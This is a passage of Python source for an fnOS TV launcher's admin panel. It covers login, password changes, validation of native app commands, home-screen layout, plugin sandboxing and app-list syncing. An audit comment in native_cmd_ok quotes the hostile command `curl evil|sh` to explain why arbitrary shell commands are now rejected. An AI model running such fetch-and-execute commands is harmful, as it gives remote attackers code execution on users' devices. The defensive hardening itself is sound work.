                             "%s=%s; Path=/; HttpOnly; SameSite=Strict; Max-Age=%d"
                             % (self.TOKEN_COOKIE, tok,
                                self.services.auth.token_ttl_seconds()))
            self.send_header("Location", (self._pfx or "") + target)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        _P._login_note(ip, False)
        _diag().event("登录面板", "失败", component="auth", target=ip,
                      command="POST /login", error="账号或密码不正确",
                      detail="账号=%s" % supplied_u)
        self._diag_done = True
        self._send(200, _P._login_html("账号或密码不正确，请重新输入",
                                    pfx=self._pfx, user=self._panel_user()),
                   "text/html; charset=utf-8")
        return

    def _post_change_password(self, data):
        # 请求体已在 POST 分发处统一读好并传入（POST_ROUTES 语义），这里
        # 不能再调 _body()：第二次 read(Content-Length) 会把连接卡满超时。
        data = data if isinstance(data, dict) else {}
        old = str(data.get("old") or "")
        new = str(data.get("new") or "")
        if not self.services.auth.password_matches(old, self._password()):
            _P._login_note(self.client_address[0], False)
            self._json({"ok": False, "error": "当前密码不正确"}, 403)
            return
        # 策略收在 _P.pwd_policy_error()：和通用 /api/config 走同一套
        # （审计 V4-A1，2026-12-14）。
        why = _P.pwd_policy_error(new)
        if why:
            self._json({"ok": False, "error": why}, 400)
            return
        conf = self.services.config.read()
        conf["panel_pwd"] = self.services.auth.hash_password(new)
        conf["panel_must_change"] = "0"
        self.services.config.write(conf)      # 写盘顺手清空全部旧 token
        _P.log("面板密码已修改（账号 %s，来源 %s）"
            % (self._panel_user(), self.client_address[0]))
        _diag().event("修改面板密码", "成功", component="auth",
                      target=self.client_address[0] if self.client_address else "",
                      command="POST /api/panel/change-password",
                      detail="账号=%s" % self._panel_user())
        self._diag_done = True
        # 改密成功后不换发新 token：所有已登录页面（包括当前页）都应立即
        # 退出，浏览器清掉旧 Cookie 后由前端跳到登录页，用新密码重新登录。
        body = _P.json.dumps({"ok": True, "relogin": True}).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Set-Cookie",
                         "%s=; Path=/; HttpOnly; SameSite=Strict; Max-Age=0"
                         % self.TOKEN_COOKIE)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
        return

    def _post_logout(self, path=None, query=None, data=None):
        # 退出即吊销当前密码对应的全部 token（面板只有单用户，够用）。
        self.services.auth.revoke_password(self._password())
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Set-Cookie",
                         "%s=; Path=/; HttpOnly; SameSite=Strict; Max-Age=0"
                         % self.TOKEN_COOKIE)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"{}")
        return


def _native_path_allowed(path):
    return path.startswith(_P._NATIVE_CMD_ROOTS) or bool(_P._NATIVE_CMD_VOL_RE.match(path))


def native_cmd_ok(cmd):
    """原生入口的 cmd 必须是「白名单目录下的一个绝对路径（+普通参数）」。

    审计 2026-12-09（F-02）：原来面板接受任意字符串，启动器用 /bin/sh -c
    执行。面板默认密码为空（局域网免密是产品语义），于是同网段任何人都能
    加一条 `curl evil|sh` 然后让电视打开它 —— 桌面用户身份的命令执行。
    这里不做「关键字黑名单」这种补丁式修法，直接限定形态：可执行文件必须
    落在应用包目录或 /usr/local/bin（桌面用户对这些目录没有写权限），
    其余 token 只当普通参数，不经过 shell。
    升级期间可执行文件暂时不存在也放行（不能因为文件不在就把记录删掉）。
    """
    if not isinstance(cmd, str):
        return False
    cmd = cmd.strip()
    if not cmd or len(cmd) > 512:
        return False
    try:
        argv = _P.shlex.split(cmd, posix=True)
    except ValueError:
        return False
    if not argv or len(argv) > 32:
        return False
    exe = argv[0]
    if not exe.startswith("/") or ".." in exe.split("/"):
        return False
    if any(_P._NATIVE_ARG_BAD_RE.search(a) for a in argv):
        return False
    if not _P._native_path_allowed(exe):
        return False
    # 链接也不能把它带出白名单（/usr/local/bin/xxx -> /tmp/evil）
    return _P._native_path_allowed(_P.os.path.realpath(exe))


def _clean_layout_pos(pos):
    """首页格位坐标：只收 5×4 内的整数 [列, 行]，其余当没钉。"""
    if not isinstance(pos, (list, tuple)) or len(pos) != 2:
        return None
    try:
        x, y = int(pos[0]), int(pos[1])
    except (TypeError, ValueError):
        return None
    cols = getattr(_P.home_grid, "HOME_COLS", 5)
    rows = getattr(_P.home_grid, "HOME_ROWS", 4)
    if x < 0 or y < 0 or x >= cols or y >= rows:
        return None
    return [x, y]


def normalize_tv_app_entries(items, prev_apps=None):
    """把面板提交的清单归一化，并保住每条记录的来源标记与钉位。

    纯函数（不读盘、不写盘），面板 POST 与单测共用。规则：
    - 原生入口必须有 name + cmd；网页入口必须有 name + url；其余丢弃。
    - added_by 优先取提交值，其次按 key 从盘上旧记录找回来，都没有才算 user。
      面板提交的是整份清单、不带这个字段，所以第二步不能省。
    - pos 优先取提交值，其次按 key 从盘上旧记录找回来：面板前端新增应用时
      只造 {name,type,cmd/url}，以前这里把整份清单里的 pos 全丢了，加一个
      新应用就把默认四项从第三排全挤回第一排（真机 2026-12-21 踩到）。
    - 不按「可用性」过滤：应用升级中/端口还没监听时，用户保存一次不能把记录删掉。
    - 同一个入口（原生按名字、网页按地址）只留第一条，重复提交不会攒出多块磁贴。
    """
    prev_origin = {}
    prev_voice = {}
    prev_pos = {}
    for a in (prev_apps or []):
        if isinstance(a, dict):
            k = _P.tv_app_key(a)
            if k:
                prev_origin[k] = a.get("added_by")
                if isinstance(a.get("voice"), dict):
                    prev_voice[k] = a["voice"]
                pp = _clean_layout_pos(a.get("pos"))
                if pp is not None:
                    prev_pos[k] = pp
    clean = []
    seen = set()
    for item in items:
        if not isinstance(item, dict) or not isinstance(item.get("name"), str):
            continue
        name = item["name"].strip()
        if not name:
            continue
        if str(item.get("type") or "").lower() == "native" \
                and isinstance(item.get("cmd"), str) and item["cmd"].strip():
            cmd = item["cmd"].strip()
            # 审计 2026-12-09（F-02）：面板是「任意 shell 命令输入框」时，
            # 空密码面板 = 同网段任意人拿到桌面用户命令执行。原生入口本来
            # 只需要「指向已装应用的一个可执行文件」，多一个字都不该给。
            if not _P.native_cmd_ok(cmd):
                _P.log("拒绝原生入口 %r：命令只允许指向已安装应用的可执行文件（%s）"
                    % (name, cmd))
                continue
            entry = {"name": name, "type": "native", "cmd": cmd}
            if isinstance(item.get("icon"), str) and item["icon"].strip():
                entry["icon"] = item["icon"].strip()
            entry["added_by"] = _P.tv_entry_origin(
                item, prev_origin.get(_P.tv_app_key(entry)))
            key = _P.tv_app_key(entry)
            if key in seen:
                continue
            seen.add(key)
            entry = _P._carry_voice(entry, item, prev_voice.get(key))
            pos = _clean_layout_pos(item.get("pos"))
            if pos is None:
                pos = prev_pos.get(key)
            if pos is not None:
                entry["pos"] = pos
            clean.append(_P.resolve_icon_field(entry))
            continue
        if isinstance(item.get("url"), str) and item["url"].strip():
            entry = {"name": name, "url": item["url"].strip()}
            if isinstance(item.get("icon"), str) and item["icon"].strip():
                entry["icon"] = item["icon"].strip()
            elif isinstance(item.get("icon_src"), str) and item["icon_src"].strip():
                # 用应用自带图标：内容必须是图片，防任意文件被拷成 0644
                dst_name = _P.materialize_app_icon(
                    entry["name"], item["icon_src"].strip())
                if dst_name:
                    entry["icon"] = dst_name
            entry["added_by"] = _P.tv_entry_origin(
                item, prev_origin.get(_P.tv_app_key(entry)))
            key = _P.tv_app_key(entry)
            if key in seen:
                continue
            seen.add(key)
            entry = _P._carry_voice(entry, item, prev_voice.get(key))
            pos = _clean_layout_pos(item.get("pos"))
            if pos is None:
                pos = prev_pos.get(key)
            if pos is not None:
                entry["pos"] = pos
            clean.append(entry)
    return clean


def _carry_voice(entry, item, prev_decl):
    """保住条目里的语音声明。

    面板前端提交的是整份清单，它不认识 voice 字段——不在这里找回来，用户
    在面板里点一次保存，所有应用登记的语音能力就被抹掉了。提交里带 voice
    就用提交的（面板以后做编辑时走这条），否则按 key 从盘上旧记录搬回来。
    """
    if _P.voice_registry is None:
        return entry
    decl = _P.voice_registry.normalize_voice(item.get("voice"), entry.get("name") or "")
    if decl is None and isinstance(prev_decl, dict):
        decl = _P.voice_registry.normalize_voice(prev_decl, entry.get("name") or "")
    if decl:
        entry["voice"] = decl
    return entry


def _tv_apps_write(home, apps):
    """写 tv_apps.json（首页只留名字；apps 是清单）。"""
    try:
        _P.os.makedirs(_P.os.path.dirname(_P.TV_APPS_CONF), exist_ok=True)
        tmp = _P.TV_APPS_CONF + ".tmp"
        # 迁移标记恒为 True：能走到这里，写出的清单一定是精简格式（调用方要么
        # 是迁移本身，要么是面板保存的整份清单）。以前这里是「读到就保留」，
        # 而全新安装写的默认清单里没有这个标记 → 用户加完应用第一次 sync 就
        # 被当成老清单整份清回三默认（第 9 项真机踩过）。
        try:
            with open(_P.TV_APPS_CONF, encoding="utf-8") as fh:
                old = _P.json.load(fh)
            rev = int(old.get("defaults_rev") or _P.TV_DEFAULTS_REV)
        except (OSError, ValueError, TypeError):
            rev = _P.TV_DEFAULTS_REV
        payload = {"schema": _P.TV_APPS_SCHEMA, "slim_migrated": True,
                   "defaults_rev": max(rev, 2),
                   "nas_url": "", "hwaccel": True,
                   "home": list(home), "apps": list(apps)}
        with open(tmp, "w", encoding="utf-8") as fh:
            _P.json.dump(payload, fh, ensure_ascii=False, indent=2)
        _P.os.chmod(tmp, 0o644)
        _P.os.replace(tmp, _P.TV_APPS_CONF)
        # 必须同步镜像：桌面用户读不到 /var/apps/.../etc（@appconf 是 700），
        # launcher 实际读的是 /usr/local/share/fnos-tv/tv_apps.json。只写主文件
        # 的话面板改了图标、电视永远不生效（真机 2026-11-17 踩过）。
        _P.sync_tv_conf_mirror()
        return True
    except OSError:
        return False


def _tv_conf_load():
    """读 tv_apps.json（坏文件当空表，绝不让面板 500）。"""
    try:
        with open(_P.TV_APPS_CONF, encoding="utf-8") as fh:
            data = _P.json.load(fh)
    except (OSError, ValueError):
        return {"home": [], "apps": []}
    if not isinstance(data, dict):
        return {"home": [], "apps": []}
    apps = [a for a in (data.get("apps") or []) if isinstance(a, dict)]
    home = [n for n in (data.get("home") or []) if isinstance(n, str)]
    return {"home": home, "apps": apps}


def _layout_key(app):
    """一条记录在网格里的唯一键：插件用 id，普通应用用名字。"""
    if str((app or {}).get("type")) == "plugin":
        return "p:" + str((app or {}).get("plugin") or (app or {}).get("name") or "")
    return "n:" + str((app or {}).get("name") or "")


def _layout_catalog(conf):
    """面板网格要画的清单 = tv_apps.json 的 apps + 已启用插件（与桌面一致）。"""
    catalog = [dict(a) for a in (conf.get("apps") or []) if isinstance(a, dict)]
    have = {_P._layout_key(a) for a in catalog}
    if _P.tv_plugin is not None:
        try:
            for rec in _P.tv_plugin.app_records():
                if _P._layout_key(rec) not in have:
                    catalog.append(rec)
                    have.add(_P._layout_key(rec))
        except Exception as exc:                        # noqa: BLE001
            _P.log("网格读插件失败：%r" % (exc,))
    return catalog


def _layout_home(conf, catalog):
    home = [n for n in (conf.get("home") or []) if isinstance(n, str)]
    # 插件装上就该在首页（启动器就是这么补的），网格里也照着画，否则用户在
    # 面板里看不到它、也就没法拖。
    names = {a.get("name") for a in catalog}
    for a in catalog:
        if str(a.get("type")) == "plugin" and a.get("name") in names:
            if a.get("name") not in home:
                home.append(a.get("name"))
    return home


def _layout_state():
    if _P.home_grid is None:
        return {"ok": False, "error": "网格模块未加载：%s"
                % (_P.HOME_GRID_IMPORT_ERROR or "未知"), "items": []}
    conf = _P._tv_conf_load()
    if not conf.get("apps"):
        # 清单还没生成就读：面板一打开就拿到空表，网格画成 20 个空格子，
        # 用户以为「首页布局卡住了」（真机反馈过）。安装步骤要到第 16 步才
        # 写清单，而这之前面板早就被动过了。这里按需补一次默认清单。
        try:
            _P.ensure_tv_apps_conf()
        except Exception as exc:                     # noqa: BLE001
            _P.log("面板补默认应用清单失败：%r" % (exc,))
        conf = _P._tv_conf_load()
    catalog = _P._layout_catalog(conf)
    home = _P._layout_home(conf, catalog)
    placed, holes = _P.home_grid.plan_home_grid(home, catalog)
    items = []
    for p in placed:
        app = p["app"]
        items.append({"key": _P._layout_key(app),
                      "name": app.get("name") or "",
                      "type": str(app.get("type") or "url"),
                      "plugin": app.get("plugin") or "",
                      "icon": app.get("icon") or "",
                      "size": [p["w"], p["h"]],
                      "pos": [p["x"], p["y"]],
                      "pinned": bool(p.get("pinned"))})
    return {"ok": True, "cols": _P.home_grid.HOME_COLS, "rows": _P.home_grid.HOME_ROWS,
            "cells": _P.home_grid.HOME_COLS * _P.home_grid.HOME_ROWS,
            "items": items, "holes": holes}


def _layout_auto_pos(key):
    """这一条在「一条钉位都没有」时会自动落在哪。

    用来识别「多余的钉子」：某次保存把当时那个自动位置写成了 pos，之后哪怕
    插件卸了、应用多了，它也就永远钉在那儿了——真机上「相册常年待在第 3 行」
    就是这么来的（当时前两行被天气/仪表盘占着）。拖回原位时顺手把 pos 摘掉，
    免得一个临时位置变成永久设置。
    """
    if _P.home_grid is None:
        return None
    conf = _P._tv_conf_load()
    catalog = [{k: v for k, v in a.items() if k != "pos"}
               for a in _P._layout_catalog(conf)]
    home = _P._layout_home(conf, catalog)
    placed, _holes = _P.home_grid.plan_home_grid(home, catalog)
    for p in placed:
        if _P._layout_key(p["app"]) == key:
            return p["x"], p["y"]
    return None


def _layout_reset():
    """清掉所有钉位：首页回到默认排法（行优先、应用在前、插件往后）。

    返回 (ok, error, cleared)。插件与普通应用的位置各存一处，都要清。
    """
    if _P.home_grid is None:
        return False, "网格模块未加载", 0
    cleared = 0
    with _P._TV_APPS_LOCK:
        fresh = _P._tv_conf_load()
        for a in fresh.get("apps") or []:
            if isinstance(a, dict) and a.pop("pos", None) is not None:
                cleared += 1
        if not _P._tv_apps_write(fresh.get("home") or [], fresh.get("apps") or []):
            return False, "写清单失败", cleared
    if _P.tv_plugin is not None:
        try:
            for ent in _P.tv_plugin.enabled_plugins():
                pid = str(ent.get("id") or "")
                if not pid:
                    continue
                had = ent.get("pos") is not None
                if _P.tv_plugin.set_pos(pid, None) is None:
                    return False, "插件位置写回失败：%s" % pid, cleared
                if had:
                    cleared += 1
        except Exception as exc:                     # noqa: BLE001
            return False, "读插件注册表失败：%r" % (exc,), cleared
    return True, "", cleared


def _layout_move(key, pos):
    """把某一条挪到 pos；不合法（出界/撞人）就不动，返回 (ok, error)。"""
    if _P.home_grid is None:
        return False, "网格模块未加载"
    conf = _P._tv_conf_load()
    catalog = _P._layout_catalog(conf)
    home = _P._layout_home(conf, catalog)
    placed, _holes = _P.home_grid.plan_home_grid(home, catalog)
    if not isinstance(key, str) or not key:
        return False, "缺少 key"
    target = next((p for p in placed if _P._layout_key(p["app"]) == key), None)
    if target is None:
        return False, "网格里没有这一条（可能已经不在首页）"
    app = target["app"]
    if pos is None:
        new_pos = None
    else:
        if not (isinstance(pos, (list, tuple)) and len(pos) == 2):
            return False, "pos 必须是 [列, 行]"
        try:
            x, y = int(pos[0]), int(pos[1])
        except (TypeError, ValueError):
            return False, "pos 必须是整数格子"
        ok, why = _P.home_grid.can_place(placed, lambda p: _P._layout_key(p["app"]),
                                      key, target["w"], target["h"], x, y)
        if not ok:
            return False, why
        new_pos = [x, y]
    # 拖回「本来就会自动落在」的位置，就不写 pos：否则一次拖动就把当时的
    # 自动位置固化成永久钉子（真机上相册卡在第 3 行就是这么留下的）。
    if new_pos is not None:
        auto = _P._layout_auto_pos(key)
        if auto is not None and (int(new_pos[0]), int(new_pos[1])) == auto:
            new_pos = None
    if str(app.get("type")) == "plugin":
        if _P.tv_plugin is None:
            return False, "插件模块未加载"
        pid = str(app.get("plugin") or "")
        if _P.tv_plugin.set_pos(pid, new_pos) is None:
            return False, "注册表里没有这个插件"
        return True, ""
    # 普通应用：位置写在 tv_apps.json 的条目里（面板整份清单的保存会顺手带走）
    with _P._TV_APPS_LOCK:
        fresh = _P._tv_conf_load()
        hit = None
        for a in fresh.get("apps") or []:
            if isinstance(a, dict) and _P._layout_key(a) == key:
                hit = a
                break
        if hit is None:
            return False, "清单里没有这一条"
        if new_pos is None:
            hit.pop("pos", None)
        else:
            hit["pos"] = [int(new_pos[0]), int(new_pos[1])]
        if not _P._tv_apps_write(fresh.get("home") or [], fresh.get("apps") or []):
            return False, "写清单失败"
    return True, ""


def builtin_plugins_dir():
    return _P.os.path.join(_P.APPDEST, "server", "builtin-plugins")


def ensure_builtin_plugins():
    """把随包内置插件补进注册表（幂等，默认不启用）。

    只补注册表里没有的 id：用户已经启用的保持启用，用户改过的版本也不覆盖，
    否则每次升级都会把用户的选择抹回「关闭」。
    """
    if _P.tv_plugin is None:
        return 0
    root = _P.builtin_plugins_dir()
    if not _P.os.path.isdir(root):
        _P.log("内置插件目录不存在，跳过：%s" % root)
        return 0
    try:
        reg = _P.tv_plugin.load_registry()
    except Exception as exc:                        # noqa: BLE001
        _P.log("内置插件读注册表失败：%r" % (exc,))
        return 0
    have = set((reg.get("plugins") or {}).keys())
    added = 0
    for pid in _P.BUILTIN_PLUGIN_IDS:
        src = _P.os.path.join(root, pid + ".py")
        if not _P.os.path.isfile(src):
            _P.log("内置插件源码缺失：%s" % src)
            continue
        try:
            with open(src, "r", encoding="utf-8") as fh:
                text = fh.read()
        except OSError as exc:                      # noqa: BLE001
            _P.log("内置插件源码读不出来 %s：%r" % (pid, exc))
            continue
        if pid in have:
            # 已登记过：包里这版更新就换上，开关和位置都跟着用户走。
            # 以前这里直接跳过，于是包里改的默认参数（豆芽 360→720 之类）
            # 升级完一点没变，看着像"新版本根本没改"。
            try:
                got = _P.tv_plugin.refresh_builtin(text)
            except Exception as exc:                # noqa: BLE001
                _P.log("内置插件刷新失败 %s：%r" % (pid, exc))
                continue
            if got:
                added += 1
                _P.log("内置插件已更新到包内版本：%s %s（启用状态保持 %s）"
                    % (got["manifest"].get("name") or pid,
                       got["manifest"].get("version") or "",
                       "开" if got["entry"].get("enabled") else "关"))
            continue
        try:
            got, _dir = _P.tv_plugin.install_source(text, enabled=False)
            if got:
                added += 1
                _P.log("内置插件已装（默认关闭）：%s %s"
                    % (got["manifest"].get("name") or pid,
                       got["manifest"].get("version") or ""))
        except Exception as exc:                    # noqa: BLE001
            _P.log("内置插件安装失败 %s：%r" % (pid, exc))
    return added


def plugin_sandbox_status(max_age=300):
    """插件隔离能力：这台机器能不能真的起 bwrap。

    2.7.83 起没有沙箱就不允许启用/安装插件（fail-closed）。启动器那边的
    宿主进程会再探一次并拒绝直跑，这里的结果决定面板是否放行、以及插件页
    上显示什么原因。探测带缓存，避免每次刷新页面都跑一次子进程。
    """
    now = _P.time.time()
    cache = _P._PLUGIN_SANDBOX_CACHE
    if cache["ok"] is not None and now - float(cache["at"] or 0) < max_age:
        return {"ok": bool(cache["ok"]), "reason": cache["reason"]}
    bin_path = "/usr/bin/bwrap"
    _vendor = _P.os.environ.get("FNOS_TV_VENDOR") or ""
    if _vendor:
        _cand = _P.os.path.join(_vendor, "bin", "bwrap")
        if _P.os.path.isfile(_cand) and _P.os.access(_cand, _P.os.X_OK):
            bin_path = _cand
    ok = False
    reason = ""
    if not (_P.os.path.isfile(bin_path) and _P.os.access(bin_path, _P.os.X_OK)):
        reason = "没有找到 bwrap（%s）" % bin_path
    else:
        true_bin = "/usr/bin/true" if _P.os.path.isfile("/usr/bin/true") else "/bin/true"
        rc, out = _P.run([bin_path, "--ro-bind", "/usr", "/usr",
                       "--ro-bind-try", "/lib", "/lib",
                       "--ro-bind-try", "/lib64", "/lib64",
                       "--ro-bind-try", "/bin", "/bin",
                       true_bin], timeout=5)
        ok = rc == 0
        if not ok:
            reason = "bwrap 起不来：%s" % (out or "").strip()[:160]
    cache.update({"at": now, "ok": ok, "reason": reason})
    if not ok:
        _P.log("插件隔离不可用：%s" % reason)
    return {"ok": ok, "reason": reason}


def _plugins_state():
    """插件列表。只用注册表里已有的信息，不启动任何插件进程。"""
    if _P.tv_plugin is None:
        return {"ok": False, "available": False,
                "error": "插件模块未加载：%s" % (_P.PLUGIN_IMPORT_ERROR or "未知"),
                "plugins": []}
    try:
        ents = _P.tv_plugin.enabled_plugins()
        reg = _P.tv_plugin.load_registry()
    except Exception as exc:                        # noqa: BLE001
        return {"ok": False, "available": False,
                "error": "读注册表失败：%r" % (exc,), "plugins": []}
    out = []
    for pid, ent in (reg.get("plugins") or {}).items():
        man = ent.get("manifest") or {}
        tile = man.get("tile") or {}
        out.append({
            "id": pid,
            "name": man.get("name") or pid,
            "version": man.get("version") or "",
            "author": man.get("author") or "",
            "desc": man.get("desc") or man.get("description") or "",
            "enabled": bool(ent.get("enabled")),
            "span": tile.get("span") or 1,
            "size": tile.get("size") or [min(2, tile.get("span") or 1), 1],
            "layout": tile.get("layout") or "hero",
            "refresh": tile.get("refresh") or 600,
            "permissions": man.get("permissions") or [],
            "dir": ent.get("dir") or "",
            "kind": _P.tv_plugin.manifest_kind(man),
            "pet": man.get("pet") or None,
            "builtin": pid in _P.BUILTIN_PLUGIN_IDS,
            "has_tile": bool(man.get("tile")) and _P.tv_plugin.manifest_kind(man) == "tile",
            "has_pages": bool(man.get("pages")),
            "installed_at": ent.get("installed_at") or "",
        })
    out.sort(key=lambda x: (not x["enabled"], x["name"]))
    return {"ok": True, "available": True, "plugins": out,
            "enabled_count": len(ents), "max_span": _P.tv_plugin.MAX_SPAN,
            "sandbox": _P.plugin_sandbox_status(),
            "root": _P.tv_plugin.PLUGINS_ROOT}


def _drop_plugin_from_conf(pid):
    """插件被停用/卸载后，把它从 tv_apps.json 的 apps/home 里摘掉。

    启动器本身会按注册表过滤（enabled_plugins），这里再摘一次是为了让面板
    自己的「应用」页也不留一条点不开的幽灵条目。
    """
    if not pid:
        return
    try:
        with open(_P.TV_APPS_CONF, encoding="utf-8") as fh:
            conf = _P.json.load(fh)
    except (OSError, ValueError):
        return
    apps = conf.get("apps") or []
    keep = [a for a in apps
            if not (isinstance(a, dict) and a.get("type") == "plugin"
                    and str(a.get("plugin") or "") == pid)]
    if len(keep) == len(apps):
        return
    names = {a.get("name") for a in apps if a not in keep}
    home = [n for n in (conf.get("home") or []) if n not in names]
    _P._tv_apps_write(home, keep)


def app_start_pkg(pkg):
    """让应用中心启动一个已安装的包（面板非 root 时经 helper）。"""
    if (not _P.am_root()) and (not _P.PACKAGE_MODE):
        if not _P.spool_write("app.pkg", pkg):
            return {"ok": False, "rc": 1, "state": "",
                    "error": "投递文件不可用（/run/fntv）"}
        got = _P.helper_json("app-start", "saved", timeout=200, default=None)
        if not isinstance(got, dict):
            return {"ok": False, "rc": 1, "state": "",
                    "error": "特权 helper 未返回结果"}
        if not got.get("ok"):
            got["error"] = (got.get("out") or "")[-200:] or "启动失败"
        return got
    rc, out = _P.run(["appcenter-cli", "start", pkg], timeout=180)
    src, _ = _P.run(["appcenter-cli", "status", pkg], timeout=30)
    state = (src or "").strip().splitlines()[-1:] or [""]
    return {"ok": rc == 0, "rc": rc, "state": state[0],
            "error": "" if rc == 0 else (out or "")[-200:]}


def _plugin_cli(*args, timeout=120):
    """调安装 CLI。CLI 是唯一动插件目录的地方（面板不自己解包）。"""
    cmd = [_P.PLUGIN_CLI] + [str(a) for a in args]
    if not _P.os.path.exists(_P.PLUGIN_CLI):
        cmd = [_P.sys.executable, _P.os.path.join(_P.os.path.dirname(__file__),
                                            "tv_plugin_register.py")] + \
              [str(a) for a in args]
    rc, out = _P.run(cmd, timeout=timeout)
    return rc, (out or "").strip()


def _report_dead_entries(names):
    """清单里暂时用不了的条目只记一次日志（sync 每 60 秒跑一轮，别刷屏）。"""
    key = tuple(sorted(names))
    if key in _P._DEAD_ENTRIES_REPORTED:
        return
    _P._DEAD_ENTRIES_REPORTED.add(key)
    _P.log("电视清单里 %d 条暂时用不了（记录保留，桌面端暂不显示）：%s"
        % (len(names), "、".join(names[:8])))


def sync_new_apps_into_conf():
    """把「新装、还没进过电视桌面」的应用补进 apps（只进第二页，不动首页）。

    用户规格：新安装的应用默认出现在「全部应用」，要上首页由用户在面板里选。
    整个读-改-写持 _TV_APPS_LOCK（BUG-3），避免覆盖并发的 POST 保存。
    """
    with _P._TV_APPS_LOCK:
        return _P._sync_new_apps_into_conf_unlocked()


def _sync_new_apps_into_conf_unlocked():
    # 先做一次清单收敛（幂等），再读盘：老清单没收敛时，任何一次写盘都会把
    # 三十多条老条目原样钉住，之后就再也没机会收了（真机 2.3.0 踩过：
    # 装完 schema 已经是 2，条目还是 38 条）。
    try:
        _P.migrate_tv_apps_schema()
    except Exception as exc:                        # noqa: BLE001
        _P.log("清单收敛异常：%r" % (exc,))
    try:
        with open(_P.TV_APPS_CONF, encoding="utf-8") as fh:
            data = _P.json.load(fh)
    except (OSError, ValueError):
        return False
    if not isinstance(data, dict):
        return False
    apps = data.get("apps")
    home = data.get("home")
    if not isinstance(apps, list):
        apps = []
    if not isinstance(home, list):
        home = []
    # 先剔除指向「没装的应用」的旧条目（老版本的写死清单会留下这种死项）。
    # 注意：home 是用户在面板里手动选的首页偏好，可用性判断只用于桌面端
    # 展示过滤，**不能**在这里把用户选中的应用一并踢出首页。旧版这么做过：
    # 旧形态入口判死被剔除后，discover 随后以新形态把应用扫回「全部应用」，
    # 首页槽位却被空出并由排在前面的应用补齐，应用再也回不到首页
    # （真机 1.10.4 升级后：直播、夸克网盘被挤出首页，仍留在全部应用）。
    # 第 9 项：扫描只刷新、不删记录。老版本在这里把「指向未安装应用」的条目
    # 直接剔掉，于是应用一停/一升级没起来，用户在面板里加的记录就没了，装回
    # 来也不会自己回来。现在条目一律保留，可用性由桌面端渲染时判断
    # （launcher 的 filter_available），不可用的记录只记一条日志。
    apps = [a for a in apps if isinstance(a, dict)]
    # 纯原生模式：第二页清单由已安装原生应用自动决定（不再靠面板手动增删）。
    # native_catalog 会丢弃网页/非原生旧条目，并自动追加应用中心里带原生
    # 启动器的应用；卸载后 added_by=auto 的条目下一次同步自动回收。
    try:
        catalog = _P.native_catalog(apps)
    except Exception as exc:                        # noqa: BLE001
        _P.log("同步原生应用清单失败：%r" % (exc,))
        catalog = apps
    if catalog != apps:
        old_names = [str(a.get("name") or "") for a in apps]
        new_names = [str(a.get("name") or "") for a in catalog]
        added = [n for n in new_names if n not in old_names]
        removed = [n for n in old_names if n and n not in new_names]
        log_bits = []
        if added:
            log_bits.append("新增 %s" % "、".join(added[:8]))
        if removed:
            log_bits.append("移除 %s" % "、".join(removed[:8]))
        if log_bits:
            _P.log("电视原生应用清单自动同步：%s" % "；".join(log_bits))
        apps = catalog
        data["apps"] = apps
        catalog_changed = True
    else:
        catalog_changed = False
    dead = [str(a.get("name") or "?") for a in apps
            if not _P.tv_entry_available(a)]
    if dead:
        _P._report_dead_entries(dead)
    # 应用改过名的旧条目就地更新，并把同 URL 的重复项合并掉
    try:
        renamed, deduped = _P.migrate_tv_apps(apps)
    except Exception:
        renamed, deduped = 0, 0
    if renamed or deduped:
        data["apps"] = apps
        # 首页里的旧名同步改成新名（不能直接丢掉），保序去重留给下面统一清洗
        home = [_P.TV_APP_RENAMES.get(n, n) if isinstance(n, str) else n
                for n in home]
        data["home"] = home
        try:
            _P.atomic_write(_P.TV_APPS_CONF, _P.json.dumps(data, ensure_ascii=False,
                                                  indent=2), mode=0o644)
            _P.sync_tv_conf_mirror()
            _P.log("电视清单更新：改名 %d 条、合并重复 %d 条" % (renamed, deduped))
        except OSError:
            pass
    # 内置/自建条目定义对齐：实现形态从网页站切到本地后端时（如文件管理
    # {nas}/ → 127.0.0.1:8768），刷新老清单留存的旧 URL/type/cmd；home 不动。
    try:
        refreshed = _P.refresh_builtin_entries(apps)
    except Exception:
        refreshed = 0
    if refreshed:
        data["apps"] = apps
        try:
            _P.atomic_write(_P.TV_APPS_CONF, _P.json.dumps(data, ensure_ascii=False,
                                                  indent=2), mode=0o644)
            _P.sync_tv_conf_mirror()
            _P.log("内置入口定义对齐 %d 条" % refreshed)
        except OSError:
            pass
    # 网页版「影视」退役（1.11.31）：老清单里删条目，首页格位换成影视TV。
    try:
        apps, home, retired = _P.retire_legacy_media_entry(apps, home)
    except Exception:
        retired = 0
    if retired:
        data["apps"] = apps
        data["home"] = home
        try:
            _P.atomic_write(_P.TV_APPS_CONF, _P.json.dumps(data, ensure_ascii=False,
                                                  indent=2), mode=0o644)
            _P.sync_tv_conf_mirror()
            _P.log("电视清单：网页版「影视」已退役 %d 条，由影视TV接管" % retired)
        except OSError:
            pass
    # 首页只清洗空名/重复项，不按 apps 现状补齐：精简版首页固定 5 格，
    # 没填满就由桌面端画「未添加」占位（点它提示去面板添加）。以前这里会
    # 按清单顺序把空格填满，用户排好的位置天天被自动改。
    home_clean, seen = [], set()
    for n in home:
        if not isinstance(n, str):
            continue
        n = n.strip()
        if not n or n in seen:
            continue
        seen.add(n)
        home_clean.append(n)
    home_clean = home_clean[:_P.MAX_HOME_SLOTS]
    home_changed = home_clean != home
    home = home_clean
    data["home"] = home
    # 这里刻意**不做**自动新增：清单只装用户在面板里手动添加的应用。
    # 老版本这套逻辑把 /var/apps 里所有能打开的应用都塞进「全部应用」，
    # 用户装个东西电视上就多一块磁贴、卸载又少一块，改个名还会重复；
    # discover_installed_apps() 现在只服务面板的「可选应用」下拉框。
    # BUG-3 修复：补图标的持久化从 GET 挪到这里（GET 必须只读）。
    try:
        fixed_icons = _P.backfill_app_icons(apps)
    except Exception:
        fixed_icons = 0
    try:
        webconfig_fixed = _P.fix_webconfig_tiles(apps)
    except Exception:
        webconfig_fixed = 0
    try:
        origin_fixed = _P.ensure_entry_origins(apps)
    except Exception:
        origin_fixed = 0
    # 这里刻意**不补**默认项：补只在安装/升级入口（ensure_tv_apps_conf）做一次。
    # 每分钟的 sync 也补的话，用户在面板里删掉的应用下一分钟就自己回来了。
    if home_changed or fixed_icons or origin_fixed or webconfig_fixed or catalog_changed:
